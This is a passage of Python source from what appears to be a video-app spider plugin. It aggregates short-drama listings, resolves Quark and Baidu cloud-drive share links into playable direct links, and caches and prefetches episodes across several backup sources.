    """把搜索/榜单结果写入缓存，供 detail 用名字/编号快速取链接。"""
    key =(name or "").strip ()
    if not key :
        return 
    cur =xd_LINK_CACHE .get (key )or {"q":[],"b":[],"t":0 }
    now =time .time ()
    if now -cur .get ("t",0 )>xd_LINK_CACHE_TTL :
        cur ={"q":[],"b":[],"t":now }
    if quark_url and quark_url not in cur ["q"]:
        cur ["q"].append (quark_url )
    if baidu_url and baidu_url not in cur ["b"]:
        cur ["b"].append (baidu_url )
    cur ["t"]=now 
    xd_LINK_CACHE [key ]=cur 
    if cover :
        xd_COVER_CACHE [key ]=(xd_SITE_ROOT +cover if cover .startswith ("/")else cover ,now )
    if episodes :
        cur ["ep"]=episodes 


def xd_lookup_links (name ,fallback_search =True ):
    """按名字取缓存中的网盘链接；缓存没有时回查 search API。"""
    key =(name or "").strip ()
    cur =xd_LINK_CACHE .get (key )
    if cur and time .time ()-cur .get ("t",0 )<=xd_LINK_CACHE_TTL and (cur ["q"]or cur ["b"]):
        return cur ["q"],cur ["b"]
    if not fallback_search or not key :
        return [],[]
    d =xd_api ("/api/search?q=%s&page=1&page_size=40"%urllib .parse .quote (key ))
    qs ,bs =[],[]
    for it in (d .get ("data")or []):
    # 只收同名条目；站点模糊搜索会带一堆别的剧
        if (it .get ("name")or "").strip ()!=key :
            continue 
        if it .get ("quark_url")and it ["quark_url"]not in qs :
            qs .append (it ["quark_url"])
        if it .get ("baidu_url")and it ["baidu_url"]not in bs :
            bs .append (it ["baidu_url"])
        xd_remember (it .get ("name"),it .get ("quark_url"),it .get ("baidu_url"),episodes =it .get ("episodes")or "")
    return qs ,bs 


def xd_vitem (name ,cover ="",remarks ="",vid =None ):
    name =(name or "").strip ()
    pic =xd_cover_or_poster (name ,cover )
    return {"vod_id":vid if vid is not None else name ,
    "vod_name":name ,
    "vod_pic":pic ,
    "vod_remarks":remarks or "网盘"}


def xd_home (filter =False ):
# 按需求关闭首页「推荐」：list 返回空，OK影视 首屏直接进入分类，不再展示推荐位。
# homeVideoContent 同步返回空，避免部分内核单独调用它又渲染出推荐内容。
    return {"class":xd_CLASSES ,
    "filters":dict ((c ["type_id"],[xd_EMPTY_FILTER ])for c in xd_CLASSES ),
    "list":[]}


def xd_homeVod ():
# 已删除「推荐」位：始终返回空列表
    return {"list":[]}


def xd_category (tid ="hot",pg ="1",filter =False ,extend =None ):
    pg =int (pg )if str (pg ).isdigit ()else 1 
    tid =str (tid or "hot")
    try :
        out ,pagecount ,total =[],pg ,0 
        if tid =="hot":
            d =xd_api ("/api/hot")
            arr =d .get ("data")or []
            for it in arr :
                nm =it .get ("name")or ""
                xd_remember (nm ,None ,None ,cover =it .get ("cover")or "")
                out .append (xd_vitem (nm ,cover =it .get ("cover")or "",
                remarks ="%s %s"%(it .get ("tags")or "","榜"+str (it .get ("rank")or ""))))
                # 榜单一次返回全部，本地分页
            total =len (out )
            pagecount =max (1 ,(total +19 )//20 )
            out =out [(pg -1 )*20 :pg *20 ]
        elif tid in ("manju_rebo","manju_xinju"):
            d =xd_api ("/api/manju")
            key ="rebo"if tid =="manju_rebo"else "xinju"
            arr =((d .get ("data")or {}).get (key )or [])
            for it in arr :
                nm =it .get ("name")or ""
                xd_remember (nm ,None ,None ,cover =it .get ("cover")or "")
                out .append (xd_vitem (nm ,cover =it .get ("cover")or "",
                remarks ="%s集 %s"%(it .get ("episodes")or "",it .get ("heat")or "")))
            total =len (out )
            pagecount =max (1 ,(total +19 )//20 )
            out =out [(pg -1 )*20 :pg *20 ]
        else :
            return {"page":1 ,"pagecount":1 ,"limit":0 ,"total":0 ,"list":[]}
        return {"page":pg ,"pagecount":pagecount ,"limit":len (out ),
        "total":total ,"list":out }
    except Exception as e :
        xd_log (xd_SITE_TAG ,"category fail",e )
        return {"page":pg ,"pagecount":pg ,"limit":0 ,"total":0 ,
        "list":[],"msg":str (e )[:160 ]}


def xd_search (wd ="",quick =False ,pg ="1"):
    if not wd :
        return {"list":[]}
    pg =int (pg )if str (pg ).isdigit ()else 1 
    word =str (wd )
    if "%"in word :
        try :
            dec =urllib .parse .unquote (word )
            if dec and dec !=word :
                word =dec 
        except Exception :
            pass 
    try :
        d =xd_api ("/api/search?q=%s&page=%d&page_size=20"%(urllib .parse .quote (word ),pg ))
        out =[]
        for it in (d .get ("data")or []):
            nm =it .get ("name")or ""
            xd_remember (nm ,it .get ("quark_url"),it .get ("baidu_url"),
            episodes =it .get ("episodes")or "")
            out .append (xd_vitem (nm ,vid =nm ,
            remarks ="%s集"%(it .get ("episodes")or "")))
        pagecount =int (d .get ("total_pages")or (pg +1 if out else pg ))
        total =int (d .get ("total")or len (out ))
        return {"page":pg ,"pagecount":pagecount ,"limit":len (out ),
        "total":total ,"list":out }
    except Exception as e :
        xd_log (xd_SITE_TAG ,"search fail",e )
        return {"list":[],"msg":str (e )[:160 ]}


        # ---- 详情加速：并发解析多条网盘链接 + 磁盘缓存（跨会话秒开）----
xd_DETAIL_CACHE_TTL =6 *3600 
xd_KV_LOCK =threading .Lock ()# 串行化缓存写入，避免预取线程与主线程同时写文件


def xd_detail_cache_key (name ):
    return "detail_"+xd_md5_hex ("d:"+(name or ""))


def xd_detail_cache_get (name ):
    try :
        c =xd_kv_get (xd_detail_cache_key (name ),None )
        if isinstance (c ,dict )and time .time ()-c .get ("t",0 )<xd_DETAIL_CACHE_TTL :
            return c .get ("data")or None 
    except Exception :
        pass 
    return None 


def xd_detail_cache_set (name ,vod ):
    try :
        with xd_KV_LOCK :
            xd_kv_set (xd_detail_cache_key (name ),{"t":time .time (),"data":vod })
    except Exception :
        pass 


        # ---- 上下集无感切换：直链缓存 + 相邻集后台预取 ----
        # 每集播放前都要从网盘换取真实直链（夸克 refresh token + preview 两次往返），
        # 这是切集卡顿的唯一根源。这里把换好的直链短时缓存，并在播第 N 集时后台预取 N+1，
        # 使用户点“下一集”时直接命中缓存（0 网络往返），达到接近无感的秒切。
xd_LINK_CACHE_TTL =15 *60 # 直链本身有时效，缓存 15 分钟足够且安全
xd_EPISODES ={}# name -> [线路1[info,...], 线路2[...], ...]
xd_PREFETCH_POOL =None 
xd_PREFETCHING =set ()


def xd_link_cache_key (info ):
    return "link_"+xd_md5_hex ("p:%s|f:%s|s:%s|u:%s"%(
    info .get ("pan")or "",info .get ("fid")or "",
    info .get ("shareId")or "",info .get ("uk")or ""))


def xd_link_cache_get (info ):
    try :
        c =xd_kv_get (xd_link_cache_key (info ),None )
        if isinstance (c ,dict )and time .time ()-c .get ("t",0 )<xd_LINK_CACHE_TTL :
            return c .get ("r")or None 
    except Exception :
        pass 
    return None 


def xd_link_cache_set (info ,r ):
    try :
        with xd_KV_LOCK :
            xd_kv_set (xd_link_cache_key (info ),{"t":time .time (),"r":r })
    except Exception :
        pass 


xd_PREFETCH_WINDOW =4 # 一次预取后续集数（窗口起点集起播多约0.5s，换后续4集秒开）
xd_DETAIL_PREFETCH_N =1 # 详情阶段只预取第 1 集：详情加载快，点第1集秒开，其余靠滚动预取


def xd_inject_episode_meta (name ,urls ):
    """给每集 info 注入剧名/线路/集号，仅此而已。
    播放地址由 _preembed_playable 在详情阶段直接嵌入每集的 _emb —— 不再用
    _nl/_nx 跨调用预取（那套依赖缓存/线程/内存索引，真机上均不可靠）。"""
    out =[]
    for li ,line in enumerate (urls ):
        segs =[]
        for ei ,seg in enumerate (line .split ("#")):
            parts =seg .split ("$",1 )
            info =xd_jloads (parts [1 ],None )if len (parts )>=2 else None 
            if not seg or not isinstance (info ,dict ):
                segs .append (seg )
                continue 
            info ["_k"],info ["_l"],info ["_i"]=name ,li ,ei 
            segs .append ("%s$%s"%(parts [0 ],xd_jdumps (info )))
        out .append ("#".join (segs ))
    return out 


xd_EMBED_WORKERS =16 


def xd_play_fast (info ):
    """详情阶段专用快速换链：直接用 scan_share 刚拿到的新鲜 share_fid_token 走
    游客直链，跳过多余的 refresh_share_token（那一步是列目录网络往返，专为
    「分享打开很久后 token 过期」设计；详情里 token 刚生成，刷新纯属浪费，
    实测 55 集从 6.14s 降到 0.91s）。失败则回退完整换链。"""
    try :
        pan =(info .get ("pan")or "")
        fid =info .get ("fid")
        tok =info .get ("share_fid_token")or ""
        is_qk =(pan =="quark")or bool (tok )
        if is_qk and fid and tok :
            q =xd_quark_get ()
            u =q ._guest_direct (fid ,tok ,info .get ("shareId")or "",
            info .get ("stoken")or "")
            if u :
                ph ={"User-Agent":xd_UA_DL ,"Referer":"https://pan.quark.cn/",
                "Accept":"*/*"}
                ck =q .get_cookie ()
                if ck :
                    ph ["Cookie"]=ck 
                if not xd_should_direct (u ,info ):
                    pu =xd_build_mt_url (u ,ph ,info .get ("thread")or xd_QUARK_THREAD ,info .get ("chunk"))
                    return {"parse":0 ,"url":pu ,"header":ph ,
                    "format":xd_qk_format (info )}
                    # __RAR5_DIRECT_GUARD__ 直出前也探测 RAR5，防 direct=1 绕过屏蔽
                try :
                    if xd_probe_rar5 (u ):
                        return {"parse":0 ,"url":"","error":xd_RAR5_TIP }
                except Exception :
                    pass 
                return {"parse":0 ,"url":u ,"header":ph ,
                "format":xd_qk_format (info )}
    except Exception as e :
        xd_log (xd_SITE_TAG ,"快速换链失败，回退完整",str (e )[:80 ])
    return xd_play_uncached (info )


def xd_preembed_playable (name ,play_url ):
    """详情阶段把第一条线路每一集的最终播放地址一次性并发解析好，嵌入每集 _emb。
    切集时 playerContent 收到的 id 自带最终地址，play() 纯本地返回 → 真正无感切换。
    不依赖磁盘缓存、不依赖后台线程、不依赖内存索引。已嵌入的集自动跳过。"""
    try :
        lines =[x for x in (play_url or "").split ("$$$")if x ]
        if not lines :
            return play_url 
        parsed ,tasks =[],[]
        for si ,seg in enumerate (lines [0 ].split ("#")):
            parts =seg .split ("$",1 )
            info =xd_jloads (parts [1 ],None )if len (parts )>=2 else None 
            if not isinstance (info ,dict ):
                parsed .append ((parts [0 ],None ))
                continue 
            parsed .append ((parts [0 ],info ))
            if "_emb"not in info :
                tasks .append ((si ,info ))
        if tasks :
            def work (t ):
                si ,info =t 
                try :
                    r =xd_play_fast (info )
                    if isinstance (r ,dict )and r .get ("url"):
                        info ["_emb"]=r 
                    else :
                        info ["_emb"]={"parse":0 ,"url":"",
                        "error":(r or {}).get ("error","换链失败")}
                except Exception as e :
                    info ["_emb"]={"parse":0 ,"url":"","error":str (e )[:120 ]}
                return t 
            with ThreadPoolExecutor (max_workers =min (len (tasks ),xd_EMBED_WORKERS ))as ex :
                list (ex .map (work ,tasks ))
            xd_log (xd_SITE_TAG ,"详情预嵌入完成",name ,"%d集"%len (tasks ))
        segs =[t if info is None else "%s$%s"%(t ,xd_jdumps (info ))for t ,info in parsed ]
        return "$$$".join (["#".join (segs )]+lines [1 :])
    except Exception as e :
        xd_log (xd_SITE_TAG ,"预嵌入失败",str (e )[:120 ])
        return play_url 


def xd_build_episode_index (name ,urls ):
    """解析播放列表，建立剧名 -> 各线路 info 列表的内存索引。"""
    if isinstance (urls ,str ):
        urls =urls .split ("$$$")if urls else []
    lines =[]
    for line in urls :
        infos =[]
        for seg in line .split ("#"):
            parts =seg .split ("$",1 )
            if len (parts )<2 :
                continue 
            info =xd_jloads (parts [1 ],None )
            if isinstance (info ,dict ):
                infos .append (info )
        lines .append (infos )
    if any (lines ):
        xd_EPISODES [name ]=lines 


def xd_prefetch_next (info ):
    """同步预取后续集：在当前调用内并发解析并写缓存，不依赖后台线程存活。
    OK影视 PY 插件在 playerContent 返回后即被回收，后台 submit 的任务根本不会执行，
    所以必须在本次同步调用内 with 池等待全部完成。失败静默，绝不影响当前播放。"""
    try :
        todo =info .get ("_nl")
        if not isinstance (todo ,list )or not todo :
        # 回退：旧缓存无 _nl，尝试从内存索引取后续窗口
            k ,li ,ei =info .get ("_k"),info .get ("_l"),info .get ("_i")
            lines =xd_EPISODES .get (k )or []if k else []
            line =lines [li ]if li is not None and li <len (lines )else []
            todo =line [ei +1 :ei +1 +xd_PREFETCH_WINDOW ]if ei is not None else []
            # 过滤已缓存 / 重复
        pending ,seen =[],set ()
        for n in todo :
            if not isinstance (n ,dict ):
                continue 
            ck =xd_link_cache_key (n )
            if ck in seen or xd_link_cache_get (n ):
                continue 
            seen .add (ck )
            pending .append (n )
        if not pending :
            return 
        def work (n ):
            try :
                rr =xd_play_uncached (n )
                if rr and not rr .get ("error"):
                    xd_link_cache_set (n ,rr )
            except Exception :
                pass 
                # with 块退出时等待全部完成 —— 同步、可靠、不依赖后台线程
        with ThreadPoolExecutor (max_workers =min (len (pending ),4 ))as ex :
            list (ex .map (work ,pending ))
    except Exception :
        pass 


def xd_prefetch_detail (name ,play_url ):
    """详情阶段预取第一条线路前 N 集直链，写入缓存。
    用户打开详情后有浏览选集的几秒，这段时间地址已提前备好，点播即命中缓存秒开。
    缓存命中的集自动跳过，不重复解析。失败静默，绝不影响详情展示。"""
    try :
        lines =[x for x in (play_url or "").split ("$$$")if x ]
        if not lines :
            return 
        infos =[]
        for seg in lines [0 ].split ("#"):
            parts =seg .split ("$",1 )
            if len (parts )<2 :
                continue 
            info =xd_jloads (parts [1 ],None )
            if isinstance (info ,dict ):
                infos .append (info )
            if len (infos )>=xd_DETAIL_PREFETCH_N :
                break 
        pending =[n for n in infos if not xd_link_cache_get (n )]
        if not pending :
            return 
        def work (n ):
            try :
                rr =xd_play_uncached (n )
                if rr and not rr .get ("error"):
                    xd_link_cache_set (n ,rr )
            except Exception :
                pass 
        with ThreadPoolExecutor (max_workers =min (len (pending ),4 ))as ex :
            list (ex .map (work ,pending ))
        xd_log (xd_SITE_TAG ,"详情预取完成",name ,"%d集"%len (pending ))
    except Exception :
        pass 


def xd_detail_from_links_parallel (links ,kind ,max_workers =6 ):
    """并发解析多条分享链接，替代木偶原版的串行 quark/baidu_detail_from_links。

    每条链接的 scan_share 是一次完整网络往返（token + 列目录），串行会叠加延迟；
    这里用线程池并发抓，再按原顺序组装播放列表，输出格式与原版完全一致。
    """
    if not links :
        return None 
    results =[None ]*len (links )

    def work (i ,link ):
        try :
            if kind =="quark":
                return (i ,xd_quark_get ().scan_share (link ))
            return (i ,xd_baidu_get ().scan_share (link ))
        except Exception as e :
            xd_log (xd_SITE_TAG ,kind ,"链接失败",str (e )[:100 ])
            return (i ,None )

    with ThreadPoolExecutor (max_workers =max_workers )as ex :
        futs =[ex .submit (work ,i ,l )for i ,l in enumerate (links )]
        for f in futs :
            try :
                i ,res =f .result ()
                results [i ]=res 
            except Exception :
                pass 

    play_from ,play_url ,content ,name =[],[],"",""
    label ="夸克"if kind =="quark"else "百度"
    for i ,res in enumerate (results ):
        if not res :
            continue 
        movie ,videos =res 
        if not videos :
            continue 
        if not name :
            name =movie or ""
        content +=links [i ]+"\n"
        vids =xd_dedup_videos (xd_sort_video_list (videos ))
        urls =[]
        for v in vids :
            if kind =="quark":
                obj ={"pan":"quark","fid":v ["fid"],
                "share_fid_token":v ["share_fid_token"],
                "pdir_fid":v ["pdir_fid"],"shareId":v ["shareId"],
                "stoken":v ["stoken"],"mode":"无限"}
                if v .get ("is_iso"):
                    obj ["iso"]=1 
            else :
                obj ={"pan":"baidu","fid":v ["fid"],"shareId":v ["shareId"],
                "uk":v ["uk"],"sekey":v ["sekey"]}
            urls .append ("%s$%s"%(xd_fmt_video_name (v ["file_name"],v ["size"]),xd_jdumps (obj )))
        if urls :
            prefix ="%s#%d"%(label ,i +1 )if len (links )>1 else label 
            # 对齐玩偶：仅夸克线路按有无 Cookie 切换显示名；百度保持"无限"
            if kind =="quark":
                suffix ="原画"if xd_quark_get ().get_cookie ()else "无限"
                play_from .append ("%s-%s"%(prefix ,suffix ))
            else :
                play_from .append ("%s-无限"%prefix )
            play_url .append ("#".join (urls ))
    if not play_from :
        raise RuntimeError ("%s：并发解析后没有可播放视频"%label )
    return {"vod_name":name or (label +"视频"),
    "vod_play_from":"$$$".join (play_from ),
    "vod_play_url":"$$$".join (play_url ),
    "vod_content":content }


def xd_detail (id =None ,*a ,**kw ):
    raw =id 
    if raw is None and a :
        raw =a [0 ]
    if isinstance (raw ,(list ,tuple )):
        raw =raw [0 ]if raw else ""
    if isinstance (raw ,dict ):
        raw =raw .get ("vod_id")or raw .get ("id")or ""
    name =(str (raw or "")).strip ()
    if not name :
        return {"list":[{"vod_id":str (raw or ""),"vod_name":"参数错误",
        "vod_content":"详情 id 是空的，请回上一页重新点一次。"}]}
        # 1) 磁盘缓存命中：直接返回，跨会话秒开
    cached =xd_detail_cache_get (name )
    if cached :
    # 对齐玩偶4k：缓存直接返回，不补元数据、不预嵌入 _emb；
    # 播放一律点播时现场解析注册全新 sid（见 _play_impl）
        xd_log (xd_SITE_TAG ,"详情缓存命中",name )
        return {"list":[cached ]}
    qs ,bs =xd_lookup_links (name ,fallback_search =True )
    vod ={"vod_id":name ,"vod_name":name ,"vod_remarks":"网盘",
    "vod_pic":xd_cover_or_poster (name ),"vod_content":""}
    if not qs and not bs :
        vod ["vod_content"]="没找到 %s 的夸克/百度分享链接（可能已下架）。"%name 
        return {"list":[vod ]}
        # 2) 夸克 / 百度两路并发解析（每路内部又并发多条链接）
    notes =[]
    outcomes ={}

    def run (kind ,links ):
        if not links :
            return (kind ,None ,"")
        try :
            return (kind ,xd_detail_from_links_parallel (links ,kind ),"")
        except Exception as e :
            return (kind ,None ,str (e )[:100 ])

    jobs =[("quark",qs ),("baidu",bs )]
    with ThreadPoolExecutor (max_workers =2 )as ex :
        futs =[ex .submit (run ,k ,l )for k ,l in jobs ]
        for f in futs :
            try :
                k ,r ,err =f .result ()
                outcomes [k ]=(r ,err )
            except Exception :
                pass 
    froms ,urls =[],[]
    for k in ("quark","baidu"):
        r ,err =outcomes .get (k ,(None ,""))
        if err :
            notes .append ("%s 没解出来：%s"%("夸克"if k =="quark"else "百度",err ))
        if not r or not r .get ("vod_play_from"):
            continue 
        froms .append (r ["vod_play_from"])
        urls .append (r ["vod_play_url"])
        if not vod .get ("vod_name"):
            vod ["vod_name"]=r .get ("vod_name")or name 
        vod ["vod_content"]=((vod .get ("vod_content")or "")+"\n"+
        (r .get ("vod_content")or "")).strip ()
    if froms :
    # 对齐玩偶4k：详情只放原始选集，不注入元数据、不建预取索引、不预嵌入 _emb。
    # 播放一律点播时现场解析注册全新 sid（见 _play_impl），
    # 避免详情一次性注册上百集 sid 超出代理上限(96)被淘汰 → 播 404。
        vod ["vod_play_from"]="$$$".join (froms )
        vod ["vod_play_url"]="$$$".join (urls )
        xd_detail_cache_set (name ,vod )
    else :
        vod ["vod_content"]=((vod .get ("vod_content")or "")+
        "\n\n抓到 %d 条链接但都没解析出视频。%s\n"
        "多半是链接失效 / 需要提取码 / 没填对应网盘 Cookie。"
        %(len (qs )+len (bs ),"；".join (notes ))).strip ()
        vod ["vod_play_from"]=""
        vod ["vod_play_url"]=""
    return {"list":[vod ]}


def xd_play_uncached (info ):
    """真正联网换取直链（原 play 的解析逻辑），供首次播放与后台预取共用。"""
    pan =info .get ("pan")or ""
    try :
        if pan =="quark":
            return xd_jloads (xd_quark_get ().play_from_info (info ),{})
        if pan =="baidu":
            return xd_jloads (xd_baidu_get ().play_from_info (info ),{})
        if info .get ("share_fid_token"):
            return xd_jloads (xd_quark_get ().play_from_info (info ),{})
        if info .get ("shareId"):
            return xd_jloads (xd_baidu_get ().play_from_info (info ),{})
    except Exception as e :
        xd_log (xd_SITE_TAG ,"play fail",str (e )[:160 ])
        return {"parse":0 ,"url":"","error":str (e )[:200 ]}
    return {"parse":0 ,"url":"","error":"不认识的播放参数"}


def xd_play_impl (flag =None ,id =None ,vipFlags =None ,*a ,**kw ):
    if id is None and a :
        id =a [0 ]
    info =xd_jloads (id ,None )if isinstance (id ,str )else (id or {})
    if not isinstance (info ,dict ):
        return {"parse":0 ,"url":"","error":"无效的播放参数"}
        # 对齐玩偶4k：点播时现场解析注册全新 sid，不读详情预嵌入的 _emb、不读链接缓存。
        # 详情一次性注册上百集 sid 会超出代理上限(96)被淘汰，旧 sid 导致播放 404。
    r =xd_play_uncached (info )
    return r if isinstance (r ,dict )else {"parse":0 ,"url":"","error":"播放解析失败"}



    # ---- [RAR5屏蔽] 包装 play：统一把哨兵转成明确提示（覆盖所有返回分支） ----
def xd_play (flag =None ,id =None ,vipFlags =None ,*a ,**kw ):
    _r =xd_play_impl (flag ,id ,vipFlags ,*a ,**kw )
    try :
        if isinstance (_r ,str ):
            if xd_RAR5_SENTINEL in _r :
                return xd_jdumps ({"parse":0 ,"url":"","error":xd_RAR5_TIP })
            return _r 
        if isinstance (_r ,dict ):
            if xd_RAR5_SENTINEL in str (_r .get ("url")or ""):
                return {"parse":0 ,"url":"","error":xd_RAR5_TIP }
            _emb =_r .get ("_emb")
            if isinstance (_emb ,dict )and xd_RAR5_SENTINEL in str (_emb .get ("url")or ""):
                return {"parse":0 ,"url":"","error":xd_RAR5_TIP }
            return _r 
        return _r 
    except Exception :
        return _r 

def xd_proxy (params =None ):
    return xd_mt_proxy_handle (params )


def xd_jd (x ):
    """内部函数返回 JSON 字符串 -> dict；已是 dict 则原样。"""
    if isinstance (x ,dict ):
        return x 
    if isinstance (x ,str ):
        try :
            return xd_jloads (x ,{})
        except Exception :
            return {}
    return {}


    # =====================================================================
    # OK影视 标准 Spider 外壳（模板3.py 结构）
    # 继承 base.spider.Spider；所有方法返回 dict；驱动逻辑复用上面的静态函数。
    # =====================================================================
def xd_init_pan_cookies (ext ):
    """从 网盘ck.json / ext 读取夸克、百度 Cookie（去掉 UC）。"""
    ck_map ={}
    for _ckp in (os .path .join (_BASE_DIR ,"网盘ck.json"),"/sdcard/网盘ck.json",
    "/storage/emulated/0/网盘ck.json"):
        try :
            if os .path .isfile (_ckp ):
                with open (_ckp ,encoding ="utf-8")as _ckf :
                    _ckd =json .load (_ckf )or {}
                if isinstance (_ckd ,dict ):
                    ck_map .update (_ckd )
        except Exception :
            pass 
    ck_file =(ext .get ("ck_file")or ext .get ("ckjson")or ext .get ("ck")
    or ext .get ("cookie_file")or "")
    if ck_file :
        txt =xd_read_ext_value (ck_file )
        if txt and txt .lstrip ().startswith ("{"):
            parsed =xd_jloads (txt ,None )
            if isinstance (parsed ,dict ):
                ck_map .update (parsed )
    qck =ck_map .get ("quarkck")or ck_map .get ("quark")or xd_read_ext_value (ext .get ("quarkck")or ext .get ("quarkcookie"))
    bck =ck_map .get ("baiduck")or ck_map .get ("baidu")or xd_read_ext_value (ext .get ("baiduck")or ext .get ("baiducookie"))
    buid =(ck_map .get ("userId")or ck_map .get ("userid")or ck_map .get ("baidu_userid")
    or ck_map .get ("baidu_uk")or ck_map .get ("baiduserid")
    or xd_read_ext_value (ext .get ("userId")or ext .get ("baidu_userid")
    or ext .get ("baidu_uk")or ext .get ("baiduserid")or ""))
    if qck :
        xd_quark_get ().set_cookie (qck )
    if bck :
        xd_baidu_get ().set_cookie (bck )
    if buid :
        xd_kv_set ("baidu_userid",str (buid ).strip ())
    xd_log (xd_SITE_TAG ,"init  夸克:%s 百度:%s(免登录可播)"
    %("已配置"if qck else "游客","已配置"if bck else "需CK"))


# =====================================================================
# 内置线路：久久短剧 / 新短剧 / 4K河豚
# 说明：久久(20.90kan.cc)、新短剧(duanjuso.online) 两个网盘源整段内嵌，
#       新短剧的顶层名字全部加了 xd_ 前缀避免与久久同底座重名；
#       4K河豚复用上面的河豚客户端，只额外暴露 4K/蓝光/原画 那几条线。
# =====================================================================
_MX3_JJ = "久久·"
_MX3_XD = "新短剧·"
_MX3_BF = "风暴·"
_MX3_4K = "4K河豚·"
_MX3_DJG = "短剧狗·"
# 可作为补位源的线路前缀（集数最多的那条拿去填红果线路的缺集）
_POOL_SRC = ("河豚", "暴风", "风暴", "久久", "新短剧", "短剧狗")
_MX3_CACHE = {}
_MX3_MISS = {}
_MX3_WARMING = set()
_MX3_TTL = 1800


def _mx3_norm(title):
    return re.sub(r"[\s　]+", "", str(title or "")).lower()


def _mx3_split(prefix, data):
    """把网盘源的 detail 结果拆成 [(线路名, 集列表blob)]。"""
    try:
        vod = ((data or {}).get("list") or [{}])[0]
        froms = str(vod.get("vod_play_from") or "").split("$$$")
        urls = str(vod.get("vod_play_url") or "").split("$$$")
        out = []
        for nm, u in zip(froms, urls):
            nm, u = str(nm or "").strip(), str(u or "").strip()
            if not nm or not u:
                continue
            if not [e for e in u.split("#") if e]:
                continue
            out.append((prefix + nm, u))
        return out
    except Exception:
        return []


_MX3_DECOR = re.compile(r"[（(【\[].*?[)）】\]]|第[一二三四五六七八九十0-9]+[部季集]|短剧|全集|合集|高清|未删减")


def _mx3_core(name):
    """去掉「第二部」「(2026)」「短剧」这类后缀，便于跨源比剧名。"""
    s = _mx3_norm(name)
    s = _MX3_DECOR.sub("", s)
    return re.sub(r"[^0-9a-z\u4e00-\u9fff]", "", s)


def _mx3_same(a, b):
    """剧名判定：完全一致，或一方包含另一方且长度差不超过 4 个字。"""
    if not a or not b:
        return False
    if a == b:
        return True
    short, long_ = (a, b) if len(a) <= len(b) else (b, a)
    if len(short) < 3:
        return False
    return short in long_ and len(long_) - len(short) <= 4


def _mx3_ok_title(data, want):
    """备用源剧名必须对得上：串剧比没线路更糟。"""
    try:
        vod = ((data or {}).get("list") or [{}])[0]
        got = _mx3_core(vod.get("vod_name"))
        return _mx3_same(want, got)
    except Exception:
        return False


def _mx3_collect(key, title, budget, cap=0, bg=False):
    """各备用源并发取线路，整体最多等 budget 秒；每个源只留 2 条线。"""
    import concurrent.futures as _cf
    rows = []
    ex = _cf.ThreadPoolExecutor(max_workers=5)
    try:
        jobs = [(_MX3_JJ, ex.submit(_mx3_jj_detail, title)),
                (_MX3_XD, ex.submit(_mx3_xd_detail, title)),
                (_MX3_BF, ex.submit(_mx3_bf_detail, title)),
                (_MX3_4K, ex.submit(_mx3_4k_detail, title)),
                (_MX3_DJG, ex.submit(_mx3_djg_detail, title, cap, bg))]
        for prefix, fut in jobs:
            try:
                data = fut.result(timeout=budget)
            except Exception:
                continue
            if _mx3_ok_title(data, _mx3_core(title)):
                rows.extend(_mx3_split(prefix, data))
    finally:
        ex.shutdown(wait=False)

    def _pick(prefix):
        cand = [x for x in rows if x[0].startswith(prefix)]
        cand.sort(key=lambda x: (len([e for e in x[1].split("#") if e]), "夸克" in x[0]),
                  reverse=True)
        if not cand:
            return []
        # 超长合集(>300 集)只留 1 条线，>800 集干脆不挂，免得详情包体爆掉
        most = len([e for e in cand[0][1].split("#") if e])
        # 少于 3 集的多半是别的季/花絮的错配，挂上去只会点开就空，直接不挂
        if most < 3 or most > 800:
            return []
        return cand[:1] if most > 300 else cand[:2]

    return _pick(_MX3_XD) + _pick(_MX3_JJ) + _pick(_MX3_BF) + _pick(_MX3_4K) + _pick(_MX3_DJG)


def _mx3_store(key, out):
    if len(_MX3_CACHE) >= 96:
        _MX3_CACHE.pop(next(iter(_MX3_CACHE)))
    _MX3_CACHE[key] = (time.time(), out)


def _mx3_warm(key, title, cap=0):
    """冷启动后台补一次：本次详情不等，下次打开就有网盘线路。"""
    if key in _MX3_WARMING:
        return
    _MX3_WARMING.add(key)

    def run():
        try:
            out = _mx3_collect(key, title, 25, cap, bg=True)
            if out:
                _mx3_store(key, out)
        except Exception:
            pass
        finally:
            _MX3_WARMING.discard(key)

    try:
        threading.Thread(target=run, daemon=True).start()
    except Exception:
        _MX3_WARMING.discard(key)


def _mx3_lines(title, cap=0):
    """久赤 / 新短剧 / 4K河豚 / 短剧狗 备用线路（缓存 30 分钟，冷启动后台预热）。"""
    key = _mx3_norm(title)
    if not key:
        return []
    ent = _MX3_CACHE.get(key)
    if ent and time.time() - ent[0] < _MX3_TTL:
        return ent[1]
    miss = _MX3_MISS.get(key)
    if miss and time.time() - miss < 120:
        return []
    out = _mx3_collect(key, title, 9, cap)
    if out:
        _mx3_store(key, out)
        _MX3_MISS.pop(key, None)
    else:
        _MX3_MISS[key] = time.time()
        _mx3_warm(key, title, cap)
    return out


def _mx3_jj_detail(title):
    try:
        return detail(title)
    except Exception:
        return None


def _mx3_xd_detail(title):
    try:
        return xd_detail(title)
    except Exception:
        return None


_MX3_4K_CLIENT = None


def _mx3_4k_client():
    """4K河豚独立客户端（自己的域名/签名/线路过滤），懒加载一次。"""
    global _MX3_4K_CLIENT
    if _MX3_4K_CLIENT is not None:
        return _MX3_4K_CLIENT
    try:
        c = _HT4KS()
        c.init("")
        _MX3_4K_CLIENT = c
    except Exception:
        return None
    return _MX3_4K_CLIENT


def _mx3_4k_detail(title):
    c = _mx3_4k_client()
    if c is None:
        return None
    try:
        r = c.searchContent(title, True, "1")
        lst = (r or {}).get("list") or []
        if not lst:
            return None
        want = _mx3_core(title)
        pick = None
        for it in lst:
            if _mx3_same(want, _mx3_core(it.get("vod_name"))):
                pick = it
                break
        if pick is None:
            return None
        return c.detailContent([str(pick.get("vod_id") or "")])
    except Exception:
        return None


# ---- 暴风(bfzy) CMS XML 接口: https://bfzyapi.com/api.php/provide/vod/at/xml/ ----
_BF_API = "https://bfzy.tv/api.php/provide/vod/at/xml/"
_BF_UA = ("Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 "
          "(KHTML, like Gecko) Chrome/126.0 Safari/537.36")


def _bf_fetch(word):
    """按剧名查暴风资源站(at/xml)，返回原始 XML 文本。"""
    url = _BF_API + "?ac=detail&wd=" + quote(str(word or ""), safe="")
    body = _http_get_bytes(url, {"User-Agent": _BF_UA}, timeout=12)
    return (body or b"").decode("utf-8", "replace")


def _bf_items(xml_text):
    """解析 CMS XML：<video><name/><id/><dl><dd flag="x">第1集$url#...</dd></dl></video>。"""
    import xml.etree.ElementTree as _ET
    out = []
    raw = str(xml_text or "").strip()
    if not raw:
        return out
    start = raw.find("<rss")
    if start < 0:
        start = raw.find("<list")
    if start > 0:
